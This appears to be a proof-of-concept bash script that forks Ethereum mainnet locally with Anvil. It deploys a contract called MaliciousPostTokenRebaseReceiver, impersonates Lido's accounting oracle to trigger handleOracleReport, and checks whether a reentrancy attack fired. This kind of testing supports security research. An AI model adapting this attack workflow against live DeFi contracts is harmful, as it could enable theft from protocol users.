#!/bin/bash

set -e

cd "$(dirname "$0")/../.."

LIDO_STETH="0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84"
MAINNET_RPC="${MAINNET_RPC:-https://eth.llamarpc.com}"
FORK_PORT="8546"
FORK_RPC="http://127.0.0.1:$FORK_PORT"

if ! pgrep -f "anvil.*--port $FORK_PORT" > /dev/null; then
    anvil --fork-url $MAINNET_RPC --port $FORK_PORT > /tmp/anvil_fork.log 2>&1 &
    sleep 5
fi

cast call $LIDO_STETH "getTotalPooledEther()" --rpc-url $FORK_RPC

cast call $LIDO_STETH "getTotalShares()" --rpc-url $FORK_RPC

cast call $LIDO_STETH "getLidoLocator()(address)" --rpc-url $FORK_RPC

LIDO_LOCATOR=$(cast call $LIDO_STETH "getLidoLocator()(address)" --rpc-url $FORK_RPC)

cast call $LIDO_LOCATOR "oracleReportComponentsForLido()(address,address,address,address,address,address,address)" --rpc-url $FORK_RPC

PRIVATE_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"

BYTECODE=$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode)

ARGS=$(cast abi-encode "constructor(address)" $LIDO_STETH)

MALICIOUS_OUTPUT=$(cast send --rpc-url $FORK_RPC --private-key $PRIVATE_KEY --create "${BYTECODE}${ARGS:2}")

MALICIOUS=$(echo "$MALICIOUS_OUTPUT" | grep "contractAddress" | awk '{print $2}')

LIDO_LOCATOR=$(cast call $LIDO_STETH "getLidoLocator()(address)" --rpc-url $FORK_RPC)

ACCOUNTING_ORACLE=$(cast call $LIDO_LOCATOR "accountingOracle()(address)" --rpc-url $FORK_RPC)

cast rpc anvil_impersonateAccount $ACCOUNTING_ORACLE --rpc-url $FORK_RPC

cast rpc anvil_setBalance $ACCOUNTING_ORACLE 0x56BC75E2D63100000 --rpc-url $FORK_RPC

cast call $MALICIOUS "reentrancyCount()" --rpc-url $FORK_RPC

cast send $LIDO_STETH "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256[],uint256)" $(date +%s) 86400 0 8645215876119150636182405 0 0 0 "[]" 0 --rpc-url $FORK_RPC --from $ACCOUNTING_ORACLE --unlocked

cast call $MALICIOUS "reentrancyCount()" --rpc-url $FORK_RPC

cast call $MALICIOUS "attacked()" --rpc-url $FORK_RPC
